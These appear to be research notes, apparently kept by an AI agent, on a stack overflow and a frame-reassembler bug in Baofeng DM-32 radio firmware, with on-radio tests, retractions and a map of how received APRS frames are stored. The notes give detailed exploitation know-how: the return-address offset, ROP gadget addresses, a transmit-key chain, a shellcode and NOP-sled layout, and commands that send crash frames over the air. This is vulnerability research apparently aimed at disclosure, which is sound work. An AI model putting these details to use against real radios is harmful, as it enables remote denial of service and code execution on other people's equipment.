**📏 MEASURED ON-RADIO 2026-12-02 (fault-handler oracle, Radio A stock .032) — the addAprsRecord saved-r15 STORE model is NOT supported.** With the RAM fault handler armed ([[dm32-fault-handler-regdump]], catches any CPU exception globally → captures EPC) and RX confirmed healthy (bug#2 'RXok' write landed), I swept a *received* APRS **store** record (valid classifier head P0=0/P5=27/P6=7e + offset-marker body, no $GPRMC) at content lengths **120, 160, 200, 260, 320, 400, 500, 600 B**: **every length left the radio pinging alive, and the handler captured NO fault.** So an over-the-air store record up to 600 B does NOT smash a return address (no vec8/unmapped-fetch) and does NOT hang — the "addAprsRecord memcpy overruns its 80 B record → saved r15 → PC control" model is falsified for the STORE path on real silicon. 
**BUT the owner's observed crash is still real and unexplained**, and two things were NOT yet tested: (1) the sweep body had **no valid $GPRMC**, so the **APRS popup / detail-render path** (which parses GPRMC — the owner saw *"APRS popup is there, and screen is locked"*) was never exercised across length; the display path, not the store path, is now the prime suspect. (2) The owner's key detail — *"Radio was not hard locked, it was simply unplugged from serial"* — means the **idle loop (debuglink) kept running while the DISPLAY locked** = a **task-level hang/crash in the popup/display task**, NOT a global CPU exception (which the handler WOULD have caught). A hang has no EPC to capture, so the fault handler is the WRONG oracle for it; need a **display-task liveness oracle** (a UI/redraw counter in RAM, peeked before/after) or the owner watching the screen. **NEXT (needs owner present + RF go-ahead):** sweep a received packet that carries a valid $GPRMC through the popup/detail path, finer length grid, with a display-liveness oracle, to locate the owner's "specific length." 
**Prior retraction still stands:** the "bug#1 is NOT RF-REACHABLE / local self-DoS" conclusion is WITHDRAWN (an RX-triggered crash is remote memory corruption regardless of internal buffer plumbing); what today's measurement adds is that the *specific mechanism* is NOT the store-path return-address smash as modeled.

**📏📏 STRONGER NEGATIVE 2026-12-02 (hardened programmatic oracle, owner watching) — a received APRS *position* record does NOT lock the radio at ANY length 72..600 B.** Built a **self-contained display-task-liveness oracle** (no operator eyes): found free-running RAM counters by differential peeking on the idle radio — **UI/display-RAM counters 0x3fc20 (~10/s, a redraw counter, sits by the channel-name buf 0x3FAAC), 0x3e904 (~1.3/s), 0x3fdbc (~1/s)** advance ONLY while the display/UI task runs; **tick-ISR cluster 0x3e8b4/0x3fbd0/0x3fb24/0x3fc28/0x3e90c (~100/s)** survives a task hang; **0x3e960 is flaky (0 at idle) — DO NOT USE**; 0x3e100 is a HW/DMA pointer. Oracle logic: a length that FREEZES >=2 of the 3 UI counters (re-confirmed over a 2nd window) while tick ISRs advance + ping alive = DISPLAY-TASK hang; ping-dead/tick-frozen = hard lock; capbuf marker = CPU fault (EPC). (v1 falsely flagged 80B due to the flaky counter; the hardened v2 calibrates each counter to its own idle baseline and needs 2-of-3 + re-confirm.) **Swept valid-GPRMC records 80,88,92..156 B = ALL CLEAN** (plus the earlier offset-marker store sweep 120..600 B = all clean). Radio alive, popups cycling, exactly as the owner sees. **So record LENGTH of a GPRMC position report is NOT the trigger.**
**KEY INSIGHT why no sweep crashed:** every sweep kept a COMPLETE valid GPRMC and padded AFTER it — the popup/detail parser reads the valid comma-delimited sentence and ignores trailing bytes, so a FIELD-copy was never stressed. **Un-tested trigger shapes (the real next hypotheses):** (1) an over-long field *inside* the NMEA sentence (balloon lat/lon/comment → field-buffer overflow in the detail render); (2) a plain DMR **text/SMS** message (not position) of specific length — the received-text decoder 0x0305e10c is generic, and a text popup renders the text (length-dependent); (3) a different **DPF/SAP/header** combo routing to another handler. Oracle scripts: scratchpad/{diff_scan.py, oracle_sweep2.py}; grid/counters above are reusable. NEXT needs owner RF go-ahead + ideally the owner's recollection of what the ORIGINAL crashing packet actually was (text vs position? source app? rough length?).

**📏📏📏 CONFOUNDS REMOVED, STILL CLEAN 2026-12-02 (owner caught two confounds) — single-packet LENGTH of a position report is DEFINITIVELY NOT the trigger.** Owner noted (a) the APRS Info list had filled with a "pile" of hits (possible full-list drop confound) and (b) every shot used the same source 1234567 (possible same-sender dedup confound). Findings: **the persistent APRS Info list + its count are NVM/flash-backed — there is NO record-count in RAM** (differential scan 0x3b000..0x3f000 over distinct-source records: a stored record only overwrites a single RAM working/display buffer ~0x3dc00..0x3de40 + writes uptime TIMESTAMPS at 0x3b79c/0x3dcc0/0x3dccc and a working-buf POINTER at 0x3dc9c — none is a count; records OVERWRITE the same slot, they do not append in RAM). So a RAM poke can't clear the list (would need an NVM write like the 2026-11-26 CPS-write, or the owner's menu-delete). Re-ran the boundary sweep with **random distinct source per shot + into the owner's freshly menu-deleted list**: content **76,78,80,82..120,128,140 B ALL CLEAN** (hardened oracle, no fault/hang). So with BOTH confounds gone, a position record of any length 76..600 B does not fault or hang. (That sweep ADDED ~21 benign records to the list — owner should menu-delete again before the next test.) **Single-packet length is exhausted. The three remaining, genuinely-untested hypotheses:** (1) **list ACCUMULATION / full-list** render or Nth-entry store overflow (matches the owner's actual observation that the crash coexisted with a pile of entries — the trigger may be the COUNT, not one packet's length; test by storing many distinct records and watching the oracle as the NVM list fills); (2) a **field-INTERNAL** overflow — an over-long field *inside* the NMEA (balloon lat/lon/comment) that the detail-render parser copies (never stressed: all sweeps kept a complete valid GPRMC and padded AFTER it, which the field parser ignores); (3) a non-position **DMR text/SMS** message type. Scripts: scratchpad/{find_aprs_count2.py, probe_count.py, sweep3_randsrc.py}.
Reliable static cross-reference of GD25080ETIG.BIN for the exact address literals settles the long-standing
conflict below (in favor of the "DISPUTED" / H2 banner):
 - `0x3ed7a` (addAprsRecord's memcpy SOURCE, the compose data buf) has **3 refs total**: `0x0305c4c4` +
   `0x0305c57c` (the APRS **compose/TX encoder**, the only WRITERS) and `0x03062f38` (F1, addAprsRecord's
   caller, READING it). **NO received-RF function writes 0x3ed7a.** (0x3ed78 len has 15 refs — all compose
   0x5c/0x5d + display/menu 0x2c/0x2d/0x31/0x35/0x36; none in the RX data path.)
 - Received DMR data flows instead to `0x3c02e` (reassembly buf, 9 refs), `0x3bfd4` (RX struct, 14 refs),
   `0x3b834` (2KB store, 4 refs) — ALL in the RX path `0x0301ed50..0x030200xx` and **bug#2's reassembler
   `0x03024fd8`** (uses 0x3bfd4).
 - **Live-radio proof (2026-12-01→02, instrumented stock+debuglink Radio A):** every attempt to smash
   addAprsRecord's saved-r15 over RF FAILED — RX'd APRS content appeared at **0x3c02e** (full, intact:
   head+GPRMC+padding+injected r15+shellcode), while **0x3ed7a stayed EMPTY** (`b1 cb 74 00`), the saved-r15
   value was **never on any task stack** (scanned 0x20000..0x30000), the memcpy ran with stale/empty source,
   and the radio only showed the **benign APRS-received modal** (idle-loop debuglink stayed ALIVE every time =
   no PC redirect). So addAprsRecord DOES run but copies the empty compose buffer, never attacker RX bytes.
 - **Net (RETRACTED — see top banner):** bug#1 geometry (addAprsRecord @0x3061fdc, saved-r15 @ record+116)
   is a real CWE-121; whether its memcpy SOURCE is RX-controlled (0x3c02e → remote-exploitable) or the
   compose buf (0x3ed7a) is being RE-MEASURED on-radio. The "NOT remote" claim is withdrawn pending that. For a REMOTE RF code-exec/DoS
   demo use **bug#2** (reassembler `0x03024fd8` write-what-where via the unbounded offset counter hijack;
   target 0x3bfd4/0x3c02e; see [[dm32-bug2-rf-write-recipe]] / DM32_BUG2_RF_WRITE_RECIPE.md). Everything in
   this file BELOW that still describes bug#1's internal geometry is correct as a CODE defect but the OTA/RF
   "DoS CONFIRMED" claims for bug#1 are the compose/PSEARCH artifacts already retracted, OR were actually
   bug#2/other. Tooling note: `csky-elf-objdump -m csky` mis-decodes many 32-bit insns as `.long`; trust
   address-literal cross-refs + live peeks over its instruction decode. Also learned: a tick-hook
   (0x423ec) poke to a faulting address HARD-locks this stock build (no watchdog reboot) = unrecoverable
   without a battery pull; there is NO known poke-to-reboot primitive on the peek/poke/ping debuglink.

**❌ RETRACTED (2026-11-27, later still) — the OTA "lockup/reproduced" claim was a MEASUREMENT ARTIFACT, NOT a crash.**
The serial PSEARCH "oracle" was the confound. PSEARCH is the CPS handshake, so polling it puts the radio into
**"PC Program" mode**; a DMR RX frame (or the serial just going quiet when a script ends) kicks it back out,
and **that EXIT shows the boot logo** — which I misread as a crash+reboot/hang. The operator spotted it
(saw the "PC Program" screen; boot logo appears on PC-Program EXIT). A clean **ZERO-SERIAL** test
(`hackrf/dmr_tx/tx_rf_only.py`, no serial port opened at all) settles it: the ~95B APRS record is **received
at PHY (RX light) but NOT stored (APRS Info list stays EMPTY) and the radio does NOT crash (UI normal).** So
bug#1 is **NOT confirmed RF-reachable** — the crafted frame does not even reach the record store over the air,
so `addAprsRecord`'s overflow is never triggered. The overflow is still a real CODE defect (static RE), but it
is **not demonstrably OTA-triggerable** with the current frame/setup. The earlier "40B safe / 95B crash"
differentials (this session AND, by the same mechanism, suspect for the 2026-11-26 session) were the
PC-Program artifact, not the 80-byte-sink boundary. bug#2 (reassembler) likewise **unconfirmed OTA** (received,
no fault). Lessons: PSEARCH is NOT a crash oracle on this radio; use the SCREEN with ZERO serial.
**OPEN (real next step):** figure out why the record isn't stored (APRS classifier/store gates, the
APRS-Info-screen gate, channel/APRS-RX config, or frame format) — get a BENIGN record to actually APPEAR in
the APRS Info list first; only then does an oversized-record overflow test mean anything.

(historical conflict note, kept for the record — the conflict is NOT resolved; the OTA "reproduction" that
briefly appeared to resolve it was the artifact retracted above:)
**✅ bug#1 OTA DoS CONFIRMED via bladeRF (2026-11-29): a single 149B oversized-APRS frame (DMR CC1/TS1) on
145.525 MHz = ch8 HARD-LOCKED the stock radio (dead, power-cycled). The channel's APRS-RX receive bit was ENABLED
(operator set it MANUALLY for the test); whether the bit is REQUIRED is UNTESTED — do NOT claim it's unneeded (the
codeplug dump showing ch8 bit off is stale, predates the manual set). My earlier-today "NOT RF-driven" banner was
WRONG — retracted.** (Setup: cable on TX1, gain 45, one 8.2s shot; see [[dm32-stock-crash-bladerf-setup]].) I over-generalized from `emu/replay_bug1.py`,
which only traced ONE receive parser (the APRS-Info classifier 0x3024e64, writes only g_3bfd4). That narrow
result does NOT refute RF-reachability: 0x3ed78 has MANY RX-path writers and the received-TEXT/SMS decoder
(0x0305e10c) was never traced. **Silicon ground truth (operator + the 2026-11-26 HW DoS): transmit an oversized
DMR/APRS packet → stock radio HARD-LOCKS = OTA RF DoS, CONFIRMED.** So bug#1 is RF-triggered; the exact
received→addAprsRecord chain (likely 0x0305e10c → APRS staging 0x3ed78/0x3ed7a) still needs finishing. Of
replay_bug1's tests, T1 (overflow geometry, saved r15 @ src+116) and T4 (the SEPARATE received-store 0x301fa5c
is ≤600-clamped into ~2KB) STAND; its "addAprsRecord not RF-fed" CONCLUSION does NOT. Lesson: do not let a
partial emulator trace override a direct hardware observation. **PoC STAGED for bladeRF:
`poc_staged/poc_oversized_aprs_140.sc16` (149B APRS record >> 80B slot) + `poc_bug2_dos.sc16` (bug#2 march);
fire = `python3 hackrf/dmr_tx/tx_crash.py {benign --reclen 140 | dos} --radio bladerf --dst 123 --freq <MHz>`;
NOT fired — needs operator (cable on TX1 not RX1, radio powered/on-channel, atten, power-cycle after a lockup).**
bug#2 reassembler independently RF-driven→PC-control (`emu/weaponize_bug2_e2e.py` on :1234, QEMU). The historical
banner (also correct that bug#1-RF was once disputed; now resolved in favor of RF-triggered):

**⚠️ OPEN CONFLICT (2026-11-27) [now RESOLVED above] — bug#1 RF-reachability DISPUTED.**
A QEMU full-receive-path replay (emu/replay_bug1.py, single-stepped) concludes: addAprsRecord (0x3061fdc)
copies from the LOCAL APRS *compose/TX* buffer 0x3ed7a, len=*(u16*)0x3ed78, written ONLY by the compose
encoder 0x305c58c — NEVER by RF; its sole caller F1 (0x3062970) re-reads that compose global; all 3 F1
callers are screen-gated. The RF *received*-APRS store is a DIFFERENT fn 0x301fa5c → memcpy into 0x3b834
(~2KB global) guarded by cmphsi r2,600 @0x301ffca = ≤600 into 2KB = NO overflow. If correct, bug#1 is a
LOCAL self-DoS (user composing an over-long OUTGOING msg), weaponization offset 116, NOT remotely triggerable.
**This CONTRADICTS the 2026-11-26 "HW DoS CONFIRMED" below** (40B steady / 95B hard-lockup, attributed to the
80-byte addAprsRecord buffer via APRS-RX). UNRESOLVED — reconcile BEFORE any disclosure:
  (a) Does the received-TEXT decoder 0x0305e10c actually write 0x3ed78/0x3ed7a? Prior work (line ~15, 58-64)
      claims it sets bug#1's ≤600 len clamp @0x305e142; the subagent's exhaustive 0x3ed7a-materialization
      search found ONLY compose sites (0x305c47c/0x305c512) + the F1 read (0x3062e82). One of these is wrong.
  (b) What did the 95B HW lockup actually hit — addAprsRecord, 0x301fa5c, bug#2 (0x3024fd8), or the text path?
      (Note the prior HW claim itself lacked clean per-frame repro: single 95B lockup, 140B confounded.)
Bug#2 (0x3024fd8 reassembly OOB) is UNAMBIGUOUSLY the RF-reachable primitive (QEMU full-path confirmed — see
[[dm32-hardware-trigger-status]]). Everything below this banner predates the conflict and is suspect for bug#1.

**SP PIN for code-exec (2026-11-29, QEMU on live stock .032):** RTOS = **Micrium uC/OS-III** (strings:
"uC/OS-III Idle/Tick/Stat/Timer/ISR Queue Task"; tasks: init,menu,rf,cds,gps,sound,usb,psint,SqlCheck,
ScanDisp,CallDisp,CodeSw,ShutDown,InputAlter,TmrHnd). OS_TCB: base = NamePtr-0x34, StkPtr@+0, NamePtr@+0x34,
StkBasePtr@+0x38, TaskEntryAddr@+0x3c. RX→overflow call chain: [indirect dispatch]→0x302d5ac→0x302d3f0→
0x302d1f8→F1(0x3062970)→addAprsRecord(0x3061fdc); frame depths 8+8+32+136 = **184B (0xB8)** from 0x302d5ac
entry to addAprsRecord entry (0x302d5ac dispatched indirectly, registered at 0x302d35e — static chain can't
reach the task entry). Data task = **cds** (TCB@0x3a284, blocked StkPtr **0x36304**; alt psint 0x35cbc). So
**entry_SP ≈ 0x36304 − ~0x80(loop) − 0xB8 ≈ ~0x36180**, band ~[0x36100,0x362c0]. (The old SP0=0x56000 in the
tooling was synthetic/wrong; real uC/OS-III stacks are 0x2f000-0x45000.) **Code-exec frame:** saved-r15 (content
[116:120]) = 0x362c0 + a ~384B NOP sled then sc_led_blink at content[120:] (record ~570B < the ≤600 clamp) →
any entry_SP in [0x36140,0x362c0] lands in the sled. Shellcode-runs is HW-proven on this CK803S ([[harvard-overflow-impact]]
correction). Byte-exact pin needs the RX-RAM shim (DM32_DMR_RX TODO) to trigger the real path in QEMU. See
[[dm32-stock-crash-bladerf-setup]].

**Bug:** `addAprsRecord @ 0x03061fdc` does `memcpy(dst=sp+16 [80-byte record in a 100-byte frame],
src=0x0003ed7a, len=*(u16*)0x0003ed78)`. `len` is clamped ONLY to <=600 (decoder 0x0305e10c @ 0x0305e142),
never to the record size. Frame pushes r4-r11,r15; dst+84 hits saved regs, dst+116 overwrites the saved
return address. No MMU / no stack canary / no NX on this uC/OS target => saved-LR smash. Only caller is
0x03062e88 (in 0x03062970); reachable from the on-radio "APRS Info" received-list store = no user
interaction (radio on + APRS RX). Confidence HIGH on primitive/unbounded length, MEDIUM on OTA trigger
envelope — on-hardware test: TX an APRS msg >~90B then >~130B, expect record corruption then watchdog reboot.

**Verified primitives (symbol-less image):** memcpy=0x0002b338, memset=0x0002b350, strlen=0x0306f81c,
NVM read=0x0300f71c(sel,addr,dst,len), NVM select=0x0300f594. APRS msg global 0x0003ed78 {len:u16,
data@+2, @+0x324}; 600-byte accumulator 0x0003b834; appendAprs 0x0302010c.

**Files:** writeup parser_audit/STOCK_APRS_STACK_OVERFLOW.md; summary in parser_audit/FINDINGS.md;
reusable tooling parser_audit/tools/{xref,csky,callsites}.py + win.sh (run analyzer over
firmware_analysis/GD25Q80_xip_0x03000000.dis). Open-source DM-32 family (RadioFoundry + forks) is clean;
this stock bug is the remaining real target. Ruled out as safe: 0x302a2xx (strlen of rodata consts),
0x305c54e, 0x302011e/0x3025f08 (offset-bounded), 0x3026148 (capacity-bounded TX assembly).
Related: [[eac-bounty-mac-spoof]], [[dm32-mi-rand-flaw]].

**Update (2026-11-24):** Full register+PC control (r4-r11 + return PC from a 120-byte message)
confirmed in BOTH the CK803S interpreter (parser_audit/harness/cksim.py) and real T-Head QEMU
(emu/, qemu-system-cskyv2 gdbstub). Received DMR text SMS may share this addAprsRecord
path (needs-dynamic -> would broaden the trigger to plain text). bladeRF DMR TX frames built +
self-verified in hackrf/dmr_tx/. Master summary: parser_audit/STOCK_DM32_MASTER.md. See [[dm32-stock-lc-oob]].

**Update (2026-11-25): RX -> device-register-control ROP arg-marshalling gap CLOSED, validated in real QEMU.**
The prior "no r0 gadget" was a scan artifact (regex missed the objdump tab layout). Correct sweep
(parser_audit/tools/gadget_scan.py) finds CHAINABLE arg-marshal gadgets for all 4 ABI regs (r0:149,
r1:14, r2:6, r3:6; each = set arg reg from controlled src then reach pop{..,r15}); cleanest
0x0300400e `mov r0,r4;pop r4-r11,r15`, 0x0306ca6a `mov r1,r4;pop r4-r9,r15`. C-SKY note: rts=jmp r15
(no stack pop) so pop{..,r15} sites are the chain linkers; r0-r3 aren't in push/pop lists hence the
mov-from-popped-reg gadget. Single-arg register-write routines: 0x0301e0ec (r1==0 sets bit5 of
0x160009cb), 0x0301e0c4 (writes powerTable[r0]|0x80 to 0x160009e5). emu/rop_tx_chain.py runs
TWO chains from one received APRS msg: A (r1) sets 0x160009cb 0x00->0x20; B (r0=3) sets 0x160009e5
0x00->0x8a. Both PASS.
**CORRECTION (2026-11-25): these are NOT RF-TX registers — they are HR-C7000 AUDIO-CODEC registers**
(0x160009C0+, per [[radiofoundry-dm32-hardware-spec]]; corroborated by my own [[dm32-mi-rand-flaw]] note
that the only 0x1600xxxx refs are codec DAC/ADC regs 0x160009c0-9d3). So the chains prove control-flow
reaching attacker-chosen DEVICE registers, NOT transmitter keying. QEMU also models 0x16000000 as plain
RAM (-m 384M), so the write is verified by readback, not hardware effect. The real DMR TX path is
LAYER2_TXRX_CTRL/FM_PTT (0x11000000 block), DAC channel B (PA drive), PA-select GPIOs 0x23/0x37, FD6818
(via "RF TX start"); a genuine RX->unsolicited-TX pivot must re-aim there and be confirmed on hardware.
Writeup parser_audit/STOCK_RCE_ROP.md.

**Update (2026-11-25, gap closure):** SMS->bug#1 RESOLVED (confidence MEDIUM-HIGH): the received-TEXT
decoder 0x0305e10c is GENERIC (sets aprsMsg.len from accumulated text, clamp only <=600, NO APRS-format
gate) and the DMR data dispatcher 0x0305e270 has NO separate SMS branch (handler set enumerated complete:
short-data 0x305d598 safe/16B, text 0x305e10c=bug#1, status 0x305eda4 safe, 0x301e9e8 re-vetted 16B-clamp
safe; NO IP/UDP/IHL parser exists -> RadioFoundry dmrDataGetUDP class does NOT recur; 0x3026148 is
TX-assembly not RX). So bug#1 triggers on ANY received DMR text message >=~84B (crafted APRS OR plain text
SMS), not just APRS. Also: DM-32 has NO analog APRS (bearer = DMR-only), resolving the old bearer caveat.
Residual: dynamic confirm a plain SMS reaches the shared accumulator. Writeup: parser_audit/STOCK_GAP_CLOSURE_2026-11-25.md.

**ROP TRANSMIT-KEY PROVEN (2026-11-25): emu/rop_tx_keyup.py.** The bug#1 ROP now writes the GENUINE DMR
transmit-key register, not a codec reg. Store gadget **0x030040c8** `st.w r6,(r4,0x0) ; pop r4-r7,r15`:
overflow sets r4=**0x11000408** (LAYER2_TXRX_CTRL), r6=**0x80** ("transmit next slot"), PC=gadget →
*0x11000408 = 0x80, PC→sentinel. Confirmed on the real core; MMIO tracer labels 0x11000408 as the real
modem/baseband register. Modem base 0x11000000 = 0x88<<21 (built at 0x0301e11c; the literal never appears).
Honest: QEMU backs 0x11000000 as RAM, so this proves the firmware writes the real TX-key reg; analog PA
emission still needs the hardware bench. Full single-doc writeup (md+pdf): ~/Documents/dm32_mi_research/
DM32_STOCK_FULL_WRITEUP.{md,pdf}. Vendor name corrected: it's **Baofeng** DM-32 (DP570UV) — "Baojie" was my
error (a different brand), removed from all docs; RT-4D does NOT share this image (separate Beken SoC).

**Exploitation escalated to NATIVE SHELLCODE INJECTION (2026-11-25): emu/shellcode_inject.py.** No NX on
the CK803S -> bug#1's received message carries CK803S machine code in its record bytes (322a movi r2,0x2a ;
b440 st.w r2,(r4,0)); the overflow sets saved PC=the in-RAM record addr (0x55f88) and r4=attacker ptr; the
epilogue returns INTO the injected code which runs (*0x90000=0x2a). Arbitrary code, not just ROP/PC-control.
Full construct taxonomy: parser_audit/STOCK_EXPLOITATION_CONSTRUCTS.md.

**HW BENCH STATUS (2026-11-26):** Setup = HackRF conducted via 30dB pad into the radio's BNC; digirig serial
for CPS. (1) CPS READ fully works now ([[dm32uv-cps-serial-protocol]] RESOLVED) — read the whole codeplug.
(2) Bench radio is fw DM32.01.01.046; channel 9 = DMR 145.975 simplex CC1 TS1, **data/APRS-RX display bit
(chan rec 0x1A bit2) = OFF** (and it's off on ALL channels per the infamy spec's captures). (3) Overflow
frame rebuilt to match: added MS + DMO direct-mode sync to hackrf/dmr_tx (dmr_tx.py --sync BS|MS|DMO_TS1|
DMO_TS2); dsd-fme validates the MS/DMO frames as +DMR MS/DM mode, CC1, Slot1, 0 header errors. Frames
dmr_ms_{40,95,140}.*, dmr_dmo_140.*. (4) Transmitted benign+95B+140B (MS and DMO_TS1) on 145.975; radio
stayed PSEARCH-alive = **inconclusive, NOT negative**: can't see the screen; PSEARCH only catches a hang
(not a clean watchdog reboot); reception unconfirmed (APRS-RX off; received-msg storage is UNDOCUMENTED per
infamy spec — no inbox/call-log block; one unknown region V-frame 0x07 is brick-on-READ so don't probe
blindly). TO COMPLETE: operator enables data/APRS-RX on the listening channel + watches the screen (benign->
APRS Info record; 140B-> reboot/lockup), OR authorizes a CPS WRITE (mirror of the proven read) to flip the
APRS-RX bit so reception can be read back. No blind writes were done. Full writeup: parser_audit/
DM32UV_BENCH_SESSION_2026-11-26.md. Tools: cps_read3.py, chan_parse.py, psearch_check.py.

**HW DoS CONFIRMED (2026-11-26, user authorized the CPS write):** Built `cps_write.py` (OEM write frame
`57 <addr:3 LE> 00 10 <4096>` -> 06, verified from infamy spec §5.1-5.3 AND dmrconfig_dm32 dm32_write_block).
De-risked: no-op page write -> full 819KB re-read diff = 0; then surgical flip of **ch9 byte 0x1A bit2
0x00->0x04 (APRS-RX ON)** -> full re-read diff = EXACTLY 1 byte (flash 0x0321aa). Restore point held
(dm32uv_restore_point_2026-11-26.bin; write-back = recovery). Then OTA (HackRF->30dB->BNC, 145.975, ch9,
reboot-to-normal via serial 'E' before each TX, rapid PSEARCH poll after):
**benign 40B -> STEADY (65/65 responses, healthy); 95B overflow -> HARD LOCKUP (0/33, still dead minutes
later, needs power cycle).** 140B MS+DMO also HUNG but CONFOUNDED (serial can't reboot a frozen radio, so
those ran on the already-hung radio from 95B — only 95B is cleanly attributable). Differential proves the
radio DOES receive+parse the frames (a frame it ignored couldn't crash it) and that 40B(<=80 buf) is safe
while 95B(>80) crashes — **matching the 80-byte addAprsRecord buffer exactly.** => **RF remote DoS CONFIRMED
on hardware** (hard lockup, no interaction beyond APRS-RX on a monitored DMR channel). Code-exec NOT
confirmed on HW (QEMU showed control-flow hijack plausible; Harvard arch impedes shellcode — [[harvard-overflow-impact]]).
STILL NEEDS operator power-cycling between frames for: clean per-frame repro (2-3 trials), threshold sweep
(frames dmr_ms_{50,64,72,80,88,100}.cu8 built), crash-mode (freeze vs reboot — watch screen), and NVM-
corruption diff vs dm32uv_after_aprsflip.bin. Radio is LEFT HUNG (needs power cycle) and ch9 APRS-RX is
left ON. Writeup: parser_audit/DM32UV_APRS_OVERFLOW_HW_CONFIRMED_2026-11-26.md. See [[dm32uv-cps-serial-protocol]].


---

<a id="doc-aprsoverflow-memory-notes-harvard-overflow-impact-md"></a>
## APRSOverflow/memory_notes/harvard-overflow-impact.md

---
name: harvard-overflow-impact
description: "Don't call Harvard-architecture MCU overflows \"DoS-only\" — code execution is harder, not impossible (Goodspeed)"
metadata:
  node_type: memory
  type: feedback
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-30T00:00:47.006Z
---

When characterizing memory-corruption impact on Harvard-architecture MCUs (8-bit ELAN EM78 / 8051 / PIC /
AVR, and similar split code/data parts — e.g. the classic Baofeng UV-5R-class radios), do NOT write "DoS
ceiling" or "overflow can't become RCE." The user corrected this (2026-11-25).

**Why:** Harvard machines keep code and data in separate address spaces with non-executable RAM/stack, so
classic shellcode injection into a data buffer doesn't run — but Travis Goodspeed's research on
Harvard-MCU overflows shows code execution is **harder, not impossible**. A received-data overflow can
still hijack control flow into EXISTING code (code-reuse / return-into-existing-routines), and on non-OTP
Harvard parts flash-write / self-programming paths can be abused to reach code memory. On OTP parts,
writing *new* code is blocked, but control-flow corruption (crash/hang/DoS AND code-reuse) is not.

**How to apply:** state the honest ceiling as "control-flow hijack / DoS plausible; arbitrary-shellcode
RCE architecturally impeded (Harvard split), not ruled out" — never a flat "DoS-only." Applies to the
[[dm32-family-firmware-impact]] analog UV-series writeup and any constrained-MCU impact call.

**⚠️ DOES NOT APPLY TO THE DM-32's CK803S (2026-11-29).** The DM-32/DM-32UV main CPU is a **C-SKY CK803S** —
a 32-bit core with **UNIFIED, RAM-executable** memory (no-NX), NOT a true Harvard split-address-space MCU.
**Native shellcode execution from RAM is HARDWARE-PROVEN on this chip** (the Open25/RadioFoundry playground
radio — real CK803S silicon — ran OTA-delivered overflow→shellcode: the TX-loop / LED-analog payloads executed,
2026-11-28; see [[dm32-ota-rx-test]]). So do NOT hedge DM-32 bug#1/bug#2 shellcode as "Harvard-impeded" — that
was my error (conflating the CK803S with the 8-bit analog parts). On the DM-32, the only open code-exec
questions are the stock task-stack address (for saved-r15) and an observable oracle on the no-debuglink stock
radio — NOT whether RAM code runs (it does).


---

<a id="doc-aprsoverflow-tools-readme-md"></a>
## APRSOverflow/tools/README.md

<a id="doc-aprsoverflow-tools-readme-md--aprs-overflow--tools-sorted-by-sdr-target"></a>
### APRS Overflow — tools (sorted by SDR target)

- **`hackrf/`** — scripts that fire a **HackRF**:
  - `confirm_95.py` — the single-shot 95 B "original crash" confirmation (uses `hackrf_transfer`).
- **`lib/`** — SDR-agnostic shared modules (imported, not run against an SDR directly):
  - `dm32_aprs.py` (firmware-faithful APRS builder + validator), `dmr_coding.py` / `dmr_frame.py`
    (DMR PHY/framing), `aprs_payload.py`, and `fire_corrected.py` (TX/dsd-fme helpers — also directly
    runnable as a HackRF TX: `python3 fire_corrected.py tx <own|tg5|allcall> <offset>`).

No bladeRF-only or dual-SDR scripts live here (the dual-SDR `tx_crash.py` is in the FrameReassembler folder).

> These are reference copies. Scripts import siblings by flat path; run them from the original research
> tree (`~/Documents/dm32_mi_research/hackrf/dmr_tx`) or add `lib/` to `PYTHONPATH`.


---

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md"></a>
## APRSOverflow/writeups/DM32_APRS_RECEPTION_MAP.md

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--dm-32-dp570uv--aprstext-reception-path-map-for-crafting-a-conformant-frame"></a>
### DM-32 (DP570UV) — APRS/text RECEPTION path map (for crafting a conformant frame)

Stock image `firmware_analysis/GD25Q80_xip_0x03000000.dis` (C-SKY CK803S, XIP @ 0x03000000). Purpose:
map how a RECEIVED DMR data frame is classified and routed to the APRS-Info / text store, so a benign
test record can be made to actually appear on screen (the "APRS Info list is empty" problem). Addresses
read from the clean disassembly this session; this is a **reception/format** map, not an exploitation trace.

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--path-receive--classify--dispatch--text-store--display-gate"></a>
#### Path: receive → classify → dispatch → text store → **display gate**

```
DMR data bursts ─► reassembly ─► (data-event classifier posts event bit) ─► dispatcher 0x0305e270
      (event 9 status byte, flags struct 0x0002f02c + 0x600 + id; get=0x300cdc8, clear=0x300ce80)
   dispatcher 0x0305e270 bit-dispatch on the event-9 status byte:
      bit1 → 0x0305d598   short-data / ARS         (16-byte buffer 0x0003de38, cmphs 16 — bounded)
      bit2 → 0x0305e10c   RECEIVED TEXT / APRS      ◄── the APRS-Info path
      bit8 → 0x0301e9e8   (16-byte-clamped) + status compare 0x0305eda4
```

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--the-textaprs-handler-0x0305e10c"></a>
##### The text/APRS handler `0x0305e10c`

Itself keyed on a second event (id 13, bits 1 and 2 — two text sub-streams). For a set bit it:

1. `0x0305d150` — fetch the received text buffer/length; bail if empty.
2. `0x0302012c` → `st.h` to **`aprsMsg.len` (0x0003ed78)**; `0x03020134` → `st.w` to `0x0003ed78+0x324`.
3. **Length clamp:** `movi r3,599; cmphs r3,len; else len=600` → `aprsMsg.len` capped at 600 (the
   transport cap; this is the same `aprsMsg` global the overflow writeups reference).
4. Copy the text into `0x0003f83c` (`0x0302013c`), NUL-terminate at `len`.
5. `0x030539b0` classify the text; then:
6. **► DISPLAY GATE ◄**  `ld.b (0x000389fc); andi 0x40; bez → skip store`.
   Only if **bit 0x40 of the settings byte `0x000389fc` is SET** does it call the store/display
   `0x03061540` (which populates the on-screen APRS Info record). `0x03061540` re-checks the same
   `0x000389fc & 0x40` internally.

<a id="doc-aprsoverflow-writeups-dm32-aprs-reception-map-md--the-likely-reason-the-aprs-info-list-is-empty"></a>
#### The likely reason the APRS Info list is EMPTY

**`0x000389fc` bit 0x40 is a settings gate.** It is loaded into RAM from the codeplug by the
settings-apply code (writers at `0x03011520`, `0x030115f4`, `0x03011644`, `0x03011668`, `0x0301198c`,
`0x03011a86`, …). When the bit is clear, a received record is **decoded but never stored/displayed** —
exactly the observed "RX light, but APRS Info list empty." So the blocker is most plausibly a **radio
setting (APRS receive/display enable), not a malformed packet.**

Note the distinction from the earlier per-channel CPS flip (channel record byte `0x1A` bit2): `0x000389fc`
is a GLOBAL settings byte in RAM. Both may need to be on; the global gate here is the one in the store path.

